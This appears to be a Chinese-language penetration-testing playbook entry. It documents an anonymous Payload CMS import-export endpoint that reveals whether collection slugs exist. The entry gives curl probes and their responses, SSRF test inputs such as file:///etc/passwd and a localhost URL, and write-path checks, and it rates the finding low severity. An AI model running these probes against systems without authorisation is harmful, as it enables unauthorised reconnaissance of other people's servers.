# Payload CMS POST /api/imports/preview-data 匿名可达 → 集合 slug 存在性 oracle

> 目标形态：Payload CMS + `@payloadcms/plugin-import-export`，`imports` 集合已注册。
> 端点归属：`preview-data` 挂在 **imports 集合**上（`/api/imports/preview-data`），**不是**业务集合（`/api/<业务集合>/preview-data` 为 404）。
> 姊妹条：`payload-cms-exports-download-zerocred-schema-oracle`（同插件另一条机件端点 `/api/exports/download`，schema 回显 + oracle）。两条端点互相独立，可分别探测。

## 前置条件
- 纯匿名，零 Cookie / 零凭据，只要 CMS 主机 443 直连可达。
- 用 `--noproxy '*'` 绕开本机代理，避免代理层改写或丢弃 body（否则易出现 502/空体）。
- 探测前先跑校准锚点，排除 CDN 缓存与路径通配假阳性。

## 0. 校准锚点与归属对照（先跑）
| 请求 | 期望 |
|---|---|
| `GET /api/globals/site-settings`（Accept: application/json） | 200，字节数与 md5 在探测期间不变（示例：14738B / md5 20e8afc1…） |
| `GET /api/zzz9nope` | 404 / 47B，`Route not found "/api/zzz9nope"` |
| `POST /api/faqs/preview-data` | 404 / 56B，`Route not found "/api/faqs/preview-data"` → 端点归属 imports 集合，不是业务集合 |

## 1. 匿名可达 + 只回吐调用方自传内容（无库读）
```bash
FD=$(printf '%s' '[{"question":"q1x","answer":"a1x"}]' | base64 -w0)
curl -s -k --noproxy '*' -X POST "https://<cms-host>/api/imports/preview-data" \
  -H "Content-Type: application/json" -H "Origin: https://<cms-host>" \
  --data "{\"collectionSlug\":\"faqs\",\"fileData\":\"$FD\",\"format\":\"json\",\"previewLimit\":1}"
```
→ `HTTP 200` / 154B
```json
{"docs":[{"question":"q1x","answer":"a1x"}],"totalDocs":1,"limit":1,"page":1}
```
**判据**：回显的就是自己传进去的那一行，一个真实业务字段都没有 → 端点只做本地解析，**不构成数据通道**。别把 200 误判成"可读 users"。

## 2. 集合 slug 存在性 oracle（核心，稳定二分）
同形请求，只换 `collectionSlug`：
```
users     → HTTP 200 / 154B   （slug 合法，仍只回吐自传内容）
zzz9nope  → HTTP 400 / 51B    {"error":"Collection with slug zzz9nope not found"}
```
**判据**：两态文案稳定复现 → 可匿名二分出「已注册集合 / 不存在」。
**价值**：能枚举 `/api/access` 集合矩阵**之外**的隐藏集合（`imports`、`exports` 等），拿到后台数据模型（集合名）清单，为后续定向打点缩小范围。
**注意**：这是**存在性** oracle，不是读取 oracle。

## 3. 排除服务端请求伪造（SSRF）
```bash
--data '{"collectionSlug":"faqs","url":"file:///etc/passwd","format":"json"}'
--data '{"collectionSlug":"faqs","url":"http://127.0.0.1:1/x","format":"json"}'
```
→ `HTTP 400` / 33B `{"error":"No file data provided"}`（两者一致）
**判据**：只给 `url` 就报"没有文件数据"，说明服务端**完全不消费** `url`；取文件发生在前端浏览器侧（前端 fetch 后把 base64 塞进 `fileData`）。**不存在** server-side request validation。

## 4. 写面判死（导入写原语不成立）
详见姊妹负面条：`payload-cms-imports-write-face-acl-mask-dead`。要点：
- `POST /api/imports`（7 种体，含完全合法体）→ 全部 `403 / 70B / md5 a022617ae75020bd4f44d0240bfd0edf`
- `POST /api/users {"fileData":123}` → **同一 403 / 70B / 同 md5** → 是**集合级 ACL 掩码**，不是字段级校验
- `PATCH /api/imports/999999999` → 同掩码（无 id 存在性分层）
- `OPTIONS /api/imports` → `200 / 2B {}` + `access-control-allow-methods: PUT,PATCH,POST,GET,DELETE,OPTIONS` → 集合**真实挂载**，403 是 ACL 而非未挂载
- 专用候选端点全 404：`/api/imports/import`、`/api/imports/start`、`/api/faqs/import`、`/api/import-export/imports`
- 前端静态佐证：`ImportSaveButton` chunk 内不含 fetch，只渲染 Payload 标准 `SaveButton` → 导入提交等价于 imports 集合的标准 REST 保存

## 影响与边界（诚实口径）
- 坐实：匿名越门进入业务 handler + 集合 slug 存在性 oracle + 后台数据模型枚举。
- **未坐实**：无数据读取、无写入、无 SSRF。severity = **low**。
- 不要用它宣称能调账 / 出款 / 上分：充值回调伪造、提现绕过、后台直接出款都需要**写原语或有效凭据**，本条都不提供。

## 失败时的常见原因
- `403 / 70B`：打成了写面（`POST`/`PATCH /api/imports`），写面本来就被集合 ACL 掩码。
- `404 Route not found`：`plugin-import-export` 未安装 / `imports` 集合未注册 / Payload 大版本不同。
- `400 {"error":"No file data provided"}`：漏了 `fileData`（该端点不接受 url 取文件）。
- `200` 但返回 HTML：打到前端 SPA 或 CDN fallback，不是 CMS API 主机。
- 换 slug 一律 400：先确认拼写，并用 `users` 这类内置集合做阳性对照。
- `502 / 16B error code: 502`：走了反代/CF 且 body 被丢（带 `--path-as-is` 走 `../` 前缀时高发），改用源站直连。
- 需要固定证据：把 `.body` 与 `.hdr` 分别落盘，并对同一请求重放两次比对 md5。